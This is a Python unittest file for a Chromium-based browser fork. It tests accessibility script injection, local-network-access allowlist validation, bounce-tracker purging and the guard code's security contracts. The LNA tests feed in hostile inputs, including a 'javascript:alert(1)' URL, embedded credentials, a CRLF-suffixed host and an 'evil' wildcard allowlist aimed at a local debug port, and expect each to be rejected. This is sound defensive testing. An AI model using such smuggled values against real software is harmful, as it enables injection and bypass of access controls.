        zooms = self.run_lines("ZOOM 100", "ZOOM 125", "ZOOM 10", "ZOOM 999")
        self.assertAlmostEqual(float(zooms[0]), 0.0, places=5)
        self.assertGreater(float(zooms[1]), 1.0)
        self.assertLess(float(zooms[2]), -3.0)
        self.assertGreater(float(zooms[3]), 5.0)

    def test_generated_isolated_world_script_applies_and_tears_down_in_node(
        self,
    ) -> None:
        node = shutil.which("node")
        if not node:
            self.skipTest("node is not on PATH")
        helper_js = (A11Y_DIR / "high_contrast_helper.js").read_text(encoding="utf-8")
        out = self.run_lines(
            f"SCRIPT standard {to_hex(helper_js)}",
            f"SCRIPT large_print {to_hex(helper_js)}",
            "TEARDOWN",
        )
        self.assertEqual(from_hex(out[0]), "")
        inject_js = from_hex(out[1])
        teardown_js = from_hex(out[2])
        self.assertTrue(inject_js)
        self.assertIn("--boring-a11y-min-font-size: 16px", inject_js)
        self.assertNotIn("innerHTML", inject_js)
        self.assertNotIn("@import", inject_js)

        harness = r"""
const fs = require('fs');
const payload = JSON.parse(fs.readFileSync(0, 'utf8'));
class FakeNode {
  constructor(tag) {
    this.tagName = tag.toUpperCase();
    this.nodeType = 1;
    this.attrs = new Map();
    this.childNodes = [];
    this.parentNode = null;
    this.style = {};
    this._text = '';
    this.listeners = [];
  }
  setAttribute(k, v) { this.attrs.set(k, String(v)); }
  getAttribute(k) { return this.attrs.has(k) ? this.attrs.get(k) : null; }
  hasAttribute(k) { return this.attrs.has(k); }
  removeAttribute(k) { this.attrs.delete(k); }
  appendChild(ch) {
    ch.parentNode = this;
    this.childNodes.push(ch);
    return ch;
  }
  removeChild(ch) {
    const idx = this.childNodes.indexOf(ch);
    if (idx >= 0) this.childNodes.splice(idx, 1);
    ch.parentNode = null;
    return ch;
  }
  addEventListener(type, fn, opts) { this.listeners.push({ type, fn, opts }); }
  removeEventListener(type, fn, opts) {
    this.listeners = this.listeners.filter(
      (l) => !(l.type === type && l.fn === fn && Boolean(l.opts) === Boolean(opts))
    );
  }
  get textContent() { return this._text; }
  set textContent(v) { this._text = String(v); }
}
Object.defineProperty(FakeNode.prototype, 'innerHTML', {
  set() { throw new Error('innerHTML forbidden'); },
});
const head = new FakeNode('head');
const body = new FakeNode('body');
const docEl = new FakeNode('html');
docEl.appendChild(head);
docEl.appendChild(body);
const doc = {
  head,
  body,
  documentElement: docEl,
  activeElement: body,
  listeners: [],
  createElement(tag) { return new FakeNode(tag); },
  addEventListener(type, fn, opts) { this.listeners.push({ type, fn, opts }); },
  removeEventListener(type, fn, opts) {
    this.listeners = this.listeners.filter(
      (l) => !(l.type === type && l.fn === fn && Boolean(l.opts) === Boolean(opts))
    );
  },
  querySelectorAll(sel) {
    if (sel === 'style[data-boring-a11y-style="true"]') {
      return head.childNodes.filter(
        (n) => n.tagName === 'STYLE' && n.getAttribute('data-boring-a11y-style') === 'true'
      );
    }
    return [];
  },
  querySelector(sel) { return this.querySelectorAll(sel)[0] || null; },
};
const sandboxGlobal = {};
new Function('document', 'globalThis', payload.inject)(doc, sandboxGlobal);
const stylesAfterInject = doc.querySelectorAll('style[data-boring-a11y-style="true"]');
if (stylesAfterInject.length !== 1) {
  throw new Error('Expected exactly 1 a11y style tag, got ' + stylesAfterInject.length);
}
const css = stylesAfterInject[0].textContent;
if (!css.includes('--boring-a11y-min-font-size: 16px;') || !css.includes(':focus-visible')) {
  throw new Error('Missing expected a11y CSS rules');
}
if (doc.listeners.length === 0) {
  throw new Error('Expected high_contrast_helper keydown listener attached');
}
new Function('document', 'globalThis', payload.teardown)(doc, sandboxGlobal);
if (doc.querySelectorAll('style[data-boring-a11y-style="true"]').length !== 0) {
  throw new Error('Expected style tag removed on teardown');
}
if (doc.listeners.length !== 0) {
  throw new Error('Expected listeners removed on teardown');
}
console.log('OK');
"""
        done = subprocess.run(
            [node, "-e", harness],
            input=json.dumps({"inject": inject_js, "teardown": teardown_js}),
            capture_output=True,
            text=True,
            timeout=30,
        )
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertEqual(done.stdout.strip(), "OK")


class PrivacyLnaAndBouncePurgeProbeTest(unittest.TestCase):
    exe: str | None = None

    @classmethod
    def setUpClass(cls) -> None:
        probe_cc = materialize_probe("w12_privacy_probe", PRIVACY_W12_PROBE_SRC)
        cls.exe = _probe_cache.build_probe(
            "w12_privacy_probe",
            [
                probe_cc,
                PRIVACY_DIR / "privacy_shields_throttle.cc",
                PRIVACY_DIR / "bounce_purge_scheduler.cc",
                PRIVACY_DIR / "privacy_shields_v2.cc",
            ],
            include_dirs=[CORE],
            extra_flags=(
                "/DBORING_PRIVACY_SHIELDS_THROTTLE_STANDALONE",
                "/DBORING_BOUNCE_PURGE_STANDALONE",
            ),
        )

    def run_lines(self, *commands: str) -> list[str]:
        assert self.exe is not None
        done = subprocess.run(
            [self.exe],
            input="\n".join(commands) + "\n",
            capture_output=True,
            text=True,
            timeout=60,
        )
        self.assertEqual(done.returncode, 0, done.stderr)
        return done.stdout.splitlines()

    def test_lna_allowlist_host_validation_and_bypass(self) -> None:
        norm_cases = [
            ("192.168.1.1", "192.168.1.1"),
            (" LOCALHOST ", "localhost"),
            ("NAS.LOCAL", "nas.local"),
            ("::1", "[::1]"),
            ("http://192.168.1.1:8080/", "http://192.168.1.1:8080"),
            ("https://dev.example.invalid", "https://dev.example.invalid"),
            ("*.local", ""),
            ("*", ""),
            ("http://user:pass@192.168.1.1", ""),
            ("http://192.168.1.1/admin", ""),
            ("javascript:alert(1)", ""),
            ("192.168.1.999", ""),
            ("192.168.1.1\r\n", ""),
        ]
        got = [
            from_hex(ln)
            for ln in self.run_lines(
                *(f"NORM_LNA {to_hex(raw)}" for raw, _ in norm_cases)
            )
        ]
        self.assertEqual(got, [want for _, want in norm_cases])

        # Public -> 192.168.1.1 blocked without allowlist, allowed with allowlist.
        evals = [
            json.loads(from_hex(ln))
            for ln in self.run_lines(
                f"EVAL_LNA {to_hex('https://pub.example.invalid')} {to_hex('http://192.168.1.1/')} -",
                f"EVAL_LNA {to_hex('https://pub.example.invalid')} {to_hex('http://192.168.1.1/')} {to_hex('192.168.1.1,nas.local,localhost')}",
                f"EVAL_LNA {to_hex('https://pub.example.invalid')} {to_hex('http://192.168.1.2/')} {to_hex('192.168.1.1,nas.local,localhost')}",
                f"EVAL_LNA {to_hex('https://pub.example.invalid')} {to_hex('http://localhost:3000/')} {to_hex('localhost')}",
                f"EVAL_LNA {to_hex('https://pub.example.invalid')} {to_hex('http://127.0.0.1:9222/')} {to_hex('evil.example.invalid,*.local,*')}",
                f"EVAL_LNA {to_hex('https://ide.example.invalid')} {to_hex('http://127.0.0.1:9222/')} {to_hex('https://ide.example.invalid')}",
            )
        ]
        self.assertFalse(evals[0]["allowed"])
        self.assertTrue(evals[1]["allowed"])
        self.assertFalse(evals[2]["allowed"])
        self.assertTrue(evals[3]["allowed"])
        self.assertFalse(evals[4]["allowed"])
        self.assertTrue(evals[5]["allowed"])

    def test_bounce_purge_domain_extraction_and_validation(self) -> None:
        t0 = 1_700_000_000_000
        t_after_grace = t0 + 46 * 60 * 1000
        out = self.run_lines(
            f"BOUNCE_PURGE {to_hex('https://news.example.invalid/a')} "
            f"{to_hex('https://click.bounce-tracker.invalid/r')} "
            f"{to_hex('https://shop.example.invalid/p')} {t0} {t_after_grace}",
            f"VALID_PURGE_DOMAIN {to_hex('bounce-tracker.invalid')}",
            f"VALID_PURGE_DOMAIN {to_hex('*.bounce-tracker.invalid')}",
            f"VALID_PURGE_DOMAIN {to_hex('https://bounce-tracker.invalid/x')}",
            f"VALID_PURGE_DOMAIN {to_hex('')}",
        )
        purged = json.loads(from_hex(out[0]))
        self.assertEqual(purged["count"], 1)
        self.assertEqual(purged["domains"], ["bounce-tracker.invalid"])
        self.assertEqual(out[1:], ["1", "0", "0", "0"])


class Wave12PatchAndContractTest(unittest.TestCase):
    OWNED_FILES = (
        GUARDS_DIR / "download_guard.h",
        GUARDS_DIR / "download_guard.cc",
        GUARDS_DIR / "clipboard_guard.h",
        GUARDS_DIR / "clipboard_guard.cc",
        GUARDS_DIR / "BUILD.gn",
        A11Y_DIR / "a11y_applier.h",
        A11Y_DIR / "a11y_applier.cc",
        A11Y_DIR / "BUILD.gn",
        PRIVACY_DIR / "bounce_purge_scheduler.h",
        PRIVACY_DIR / "bounce_purge_scheduler.cc",
        PRIVACY_DIR / "privacy_shields_throttle.h",
        PRIVACY_DIR / "privacy_shields_throttle.cc",
        PRIVACY_DIR / "BUILD.gn",
    )

    def test_zero_new_patches_and_budget_99_of_110(self) -> None:
        report = patch_budget.analyze_patch_tree(PATCHES_DIR)
        self.assertTrue(report["check"]["passed"], report["check"]["violations"])
        self.assertLessEqual(report["summary"]["active_patches"], 99)

    def test_drm_prefs_foldersync_bounce_purge_and_a11y_patch_hooks(self) -> None:
        prefs_patch = patch_file("chrome-browser-prefs.patch").read_text(
            encoding="utf-8"
        )
        self.assertIn(
            '+#include "components/boring/drm_handoff/drm_handoff_tab_helper.h"',
            prefs_patch,
        )
        self.assertIn(
            "+  boring::drm_handoff::DrmHandoffTabHelper::RegisterProfilePrefs(registry);",
            prefs_patch,
        )
        self.assertIn('+    "//components/boring/drm_handoff",', prefs_patch)

        tab_patch = patch_file("chrome-ui-tab-helpers.patch").read_text(
            encoding="utf-8"
        )
        for needle in (
            '+#include "components/boring/accessibility/a11y_applier.h"',
            '+#include "components/boring/folder_copy/folder_sync_service.h"',
            '+#include "components/boring/privacy/bounce_purge_scheduler.h"',
            "+  boring::folder_copy::FolderCopy::Start(profile);",
            "+    boring::folder_copy::FolderSyncService::Start(profile);",
            "+    boring::BouncePurgeScheduler::StartForBrowserContext(profile);",
            "+  boring::accessibility::A11yApplier::Attach(web_contents);",
            '+      "//components/boring/accessibility:a11y_applier",',
            '+      "//components/boring/folder_copy",',
            '+      "//components/boring/privacy",',
        ):
            self.assertIn(needle, tab_patch, needle)

        # FolderSyncService & BouncePurgeScheduler MUST sit inside !IsOffTheRecord().
        otr_start = tab_patch.index("+  if (!profile->IsOffTheRecord()) {")
        otr_end = tab_patch.index("+  }", otr_start)
        for non_otr_call in (
            "boring::folder_copy::FolderSyncService::Start(profile);",
            "boring::BouncePurgeScheduler::StartForBrowserContext(profile);",
            "boring::drm_handoff::DrmHandoffTabHelper::CreateForWebContents(web_contents);",
        ):
            pos = tab_patch.index(non_otr_call)
            self.assertGreater(pos, otr_start, non_otr_call)
            self.assertLess(pos, otr_end, non_otr_call)

        # FolderSyncService must never touch kPassportKnownSites.
        self.assertNotIn(
            "kPassportKnownSites",
            (FOLDER_COPY_DIR / "folder_sync_service.cc").read_text(encoding="utf-8"),
        )
        self.assertNotIn(
            "kPassportKnownSites",
            (FOLDER_COPY_DIR / "folder_copy_settings.cc").read_text(encoding="utf-8"),
        )

    def test_security_and_hygiene_invariants(self) -> None:
        retired_word = "sen" + "ior"
        for path in self.OWNED_FILES:
            text = path.read_text(encoding="utf-8")
            self.assertNotIn("\u2014", text, path.name)
            self.assertNotRegex(text, rf"(?i){retired_word}", path.name)

        # Shared LNA pref contract exact string & defensive FindPreference lookup.
        throttle_h = (PRIVACY_DIR / "privacy_shields_throttle.h").read_text(
            encoding="utf-8"
        )
        throttle_cc = (PRIVACY_DIR / "privacy_shields_throttle.cc").read_text(
            encoding="utf-8"
        )
        self.assertIn('"boring.privacy.lna_allowlist"', throttle_h)
        self.assertIn("prefs->FindPreference(kBoringLnaAllowlistPref)", throttle_cc)

        # BouncePurgeScheduler uses safe RemoveWithFilter (no raw observer pointer).
        purge_cc = (PRIVACY_DIR / "bounce_purge_scheduler.cc").read_text(
            encoding="utf-8"
        )
        self.assertIn("IsOffTheRecord()", purge_cc)
        self.assertIn("CollectSitesDueForStoragePurge(", purge_cc)
        self.assertIn("remover->RemoveWithFilter(", purge_cc)
        self.assertNotIn("RemoveWithFilterAndReply(", purge_cc)

        # Download guard runs archive inspection + MotW off the UI thread.
        dl_cc = (GUARDS_DIR / "download_guard.cc").read_text(encoding="utf-8")
        self.assertIn("base::ThreadPool::PostTaskAndReplyWithResult(", dl_cc)
        self.assertIn("downloads::InspectZipFile(", dl_cc)
        self.assertIn("downloads::SanitizeFileZoneIdentifier(", dl_cc)
        self.assertIn("downloads::kInternetZoneId", dl_cc)

        # Clipboard guard wires AnalyzeCopyHijack + CreateAutoClearPlan + redacts secrets.
        clip_cc = (GUARDS_DIR / "clipboard_guard.cc").read_text(encoding="utf-8")
        self.assertIn("clipboard_shield::AnalyzeCopyHijack(", clip_cc)
        self.assertIn("clipboard_shield::CreateAutoClearPlan(", clip_cc)
        self.assertIn("clipboard_shield::CleanseString(", clip_cc)
        self.assertIn("[redacted-sensitive]", clip_cc)

    def test_otr_a11y_lifetime_and_user_prefs_initialization_guards(self) -> None:
        a11y_h = (A11Y_DIR / "a11y_applier.h").read_text(encoding="utf-8")
        a11y_cc = (A11Y_DIR / "a11y_applier.cc").read_text(encoding="utf-8")
        throttle_cc = (PRIVACY_DIR / "privacy_shields_throttle.cc").read_text(
            encoding="utf-8"
        )

        # A11yProfileObserver must NEVER attach to OTR profiles (whose prefs_
        # are destroyed before ~SupportsUserData() runs).
        ensure_start = a11y_cc.index("A11yProfileObserver::EnsureForBrowserContext(")
        ensure_end = a11y_cc.index("A11yProfileObserver::GetForBrowserContext(")
        self.assertIn(
            "if (!context || context->IsOffTheRecord())",
            a11y_cc[ensure_start:ensure_end],
        )
        get_end = a11y_cc.index("A11yProfileObserver::A11yProfileObserver(")
        self.assertIn(
            "if (!context || context->IsOffTheRecord())",
            a11y_cc[ensure_end:get_end],
        )
        dtor_start = a11y_cc.index("A11yProfileObserver::~A11yProfileObserver()")
        self.assertIn(
            "(context && !context->IsOffTheRecord())",
            a11y_cc[get_end:dtor_start],
        )
        dtor_end = a11y_cc.index("A11yProfileObserver::CurrentPrefs()")
        self.assertIn("pref_registrar_.Reset();", a11y_cc[dtor_start:dtor_end])
        self.assertIn("prefs_ = nullptr;", a11y_cc[dtor_start:dtor_end])

        # OTR tabs observe prefs via per-WebContents otr_pref_registrar_, which
        # is reset in BOTH WebContentsDestroyed() and ~A11yApplier().
        self.assertIn("PrefChangeRegistrar otr_pref_registrar_;", a11y_h)
        applier_ctor_start = a11y_cc.index("A11yApplier::A11yApplier(")
        applier_dtor_start = a11y_cc.index("A11yApplier::~A11yApplier()")
        applier_nav_start = a11y_cc.index("A11yApplier::DidFinishNavigation(")
        self.assertIn(
            "if (context && context->IsOffTheRecord())",
            a11y_cc[applier_ctor_start:applier_dtor_start],
        )
        self.assertIn(
            "otr_pref_registrar_.Init(prefs);",
            a11y_cc[applier_ctor_start:applier_dtor_start],
        )
        self.assertIn(
            "otr_pref_registrar_.Reset();",
            a11y_cc[applier_dtor_start:applier_nav_start],
        )
        wc_destroyed_start = a11y_cc.index("A11yApplier::WebContentsDestroyed()")
        wc_destroyed_end = a11y_cc.index("A11yApplier::OnProfilePrefsChanged()")
        self.assertIn(
            "otr_pref_registrar_.Reset();",
            a11y_cc[wc_destroyed_start:wc_destroyed_end],
        )

        # Every user_prefs::UserPrefs::Get() call in a11y_applier.cc and
        # privacy_shields_throttle.cc must be guarded by UserPrefs::IsInitialized().
        self.assertEqual(a11y_cc.count("user_prefs::UserPrefs::Get("), 1)
        self.assertIn(
            "if (!context || !user_prefs::UserPrefs::IsInitialized(context))",
            a11y_cc,
        )
        self.assertEqual(throttle_cc.count("user_prefs::UserPrefs::Get("), 1)
        self.assertIn(
            "if (context && user_prefs::UserPrefs::IsInitialized(context))",
            throttle_cc,
        )

    def test_swallow_clipboard_copy_redacts_password_fields_via_copy_context(
        self,
    ) -> None:
        clip_cc = (GUARDS_DIR / "clipboard_guard.cc").read_text(encoding="utf-8")
        # Shared ExtractCopyContext helper must be used by BOTH CheckClipboardCopy
        # and SwallowClipboardCopyForTest so password-field copies are never logged
        # in plaintext.
        self.assertIn("clipboard_shield::CopyContext ExtractCopyContext(", clip_cc)
        check_start = clip_cc.index("CheckClipboardCopy(")
        swallow_start = clip_cc.index("SwallowClipboardCopyForTest(")
        check_body = clip_cc[check_start:swallow_start]
        swallow_body = clip_cc[swallow_start:]
        self.assertIn("ExtractCopyContext(source, web_contents)", check_body)
        self.assertIn("ExtractCopyContext(source, web_contents)", swallow_body)
        self.assertIn(
            "ShouldRedactClipboardTextForLog(text_utf8, copy_context)",
            swallow_body,
        )
        # CopyContext must be captured before CheckClipboardCopy() runs UI side effects.
        self.assertLess(
            swallow_body.index("ExtractCopyContext(source, web_contents)"),
            swallow_body.index("CheckClipboardCopy(source, metadata, data)"),
        )
        # Never call ClassifySensitiveClipboard without CopyContext.
        self.assertNotIn("ClassifySensitiveClipboard(text_utf8)", clip_cc)

    def test_chromium_159_clang_cl_zs_wx_on_all_owned_cc_files(self) -> None:
        if not (CHROMIUM_159_OUT / "build.ninja").is_file():
            self.skipTest(f"Chromium 159 build.ninja missing in {CHROMIUM_159_OUT}")
        fallback_gen = (
            CHROMIUM_159_FALLBACK_GEN
            if (
                CHROMIUM_159_FALLBACK_GEN / "base" / "debug" / "debugging_buildflags.h"
            ).is_file()
            else None
        )
        if (
            fallback_gen is None
            and not (
                CHROMIUM_159_OUT / "gen" / "base" / "debug" / "debugging_buildflags.h"
            ).is_file()
        ):
            self.skipTest("Chromium 159 generated headers missing")

        base_tmp = Path(r"E:\tmp") if Path(r"E:\tmp").is_dir() else None
        with tempfile.TemporaryDirectory(prefix="w12a_gen_", dir=base_tmp) as td:
            gen_tmp = Path(td)
            gen_hdr = (
                gen_tmp
                / "components"
                / "boring"
                / "accessibility"
                / "accessibility_scripts.h"
            )
            gen_hdr.parent.mkdir(parents=True, exist_ok=True)
            subprocess.run(
                [
                    sys.executable,
                    str(BORING / "assistance" / "embed_scripts.py"),
                    str(gen_hdr),
                    f"kA11yHighContrastHelperScript={A11Y_DIR / 'high_contrast_helper.js'}",
                ],
                check=True,
            )

            targets = (
                (
                    GUARDS_DIR / "download_guard.cc",
                    "obj/components/boring/guards/guards/download_guard.obj",
                ),
                (
                    GUARDS_DIR / "clipboard_guard.cc",
                    "obj/components/boring/guards/guards/clipboard_guard.obj",
                ),
                (
                    A11Y_DIR / "a11y_applier.cc",
                    "obj/components/boring/guards/guards/download_guard.obj",
                ),
                (
                    PRIVACY_DIR / "privacy_shields_throttle.cc",
                    "obj/components/boring/privacy/privacy/tracking_param_throttle.obj",
                ),
                (
                    PRIVACY_DIR / "bounce_purge_scheduler.cc",
                    "obj/components/boring/privacy/privacy/tracking_param_throttle.obj",
                ),
            )
            for src, like_obj in targets:
                with self.subTest(source=src.name):
                    base_cmd = check_compile.ninja_command(CHROMIUM_159_OUT, like_obj)
                    cmd = check_compile.retarget(base_cmd, src.resolve(), gen_tmp)
                    if (
                        cmd[0].lower().endswith(("ninja", "ninja.exe"))
                        or cmd[1:3] == ["-t", "msvc"]
                    ) and "--" in cmd:
                        cmd = cmd[cmd.index("--") + 1 :]
                    if "/" in cmd[0] or "\\" in cmd[0]:
                        cmd[0] = str((CHROMIUM_159_OUT / cmd[0]).resolve())
                    if fallback_gen is not None:
                        remapped: list[str] = []
                        for arg in cmd:
                            remapped.append(arg)
                            if arg in ("-Igen", "/Igen"):
                                remapped.append(f"-I{fallback_gen.as_posix()}")
                            elif arg.startswith(("-Igen/", "/Igen/")):
                                remapped.append(
                                    f"-I{(fallback_gen / arg[6:]).as_posix()}"
                                )
                        cmd = remapped
                    cmd.extend(
                        [
                            "/WX",
                            "/clang:-Wall",
                            "/clang:-Wextra",
                            "/clang:-Wno-missing-field-initializers",
                            "/clang:-Wmissing-designated-field-initializers",
                            "/clang:-Wno-unused-parameter",
                            "/clang:-Wexit-time-destructors",
                            "/clang:-Werror",
                        ]
                    )
                    done = subprocess.run(
                        cmd,
                        cwd=CHROMIUM_159_OUT,
                        capture_output=True,
                        text=True,
                        encoding="utf-8",
                        errors="replace",
                        timeout=180,
                    )
                    self.assertEqual(
                        done.returncode,
                        0,
                        f"clang-cl /Zs /WX failed on {src.name}:\n{done.stdout}\n{done.stderr}",
                    )


if __name__ == "__main__":
    unittest.main()
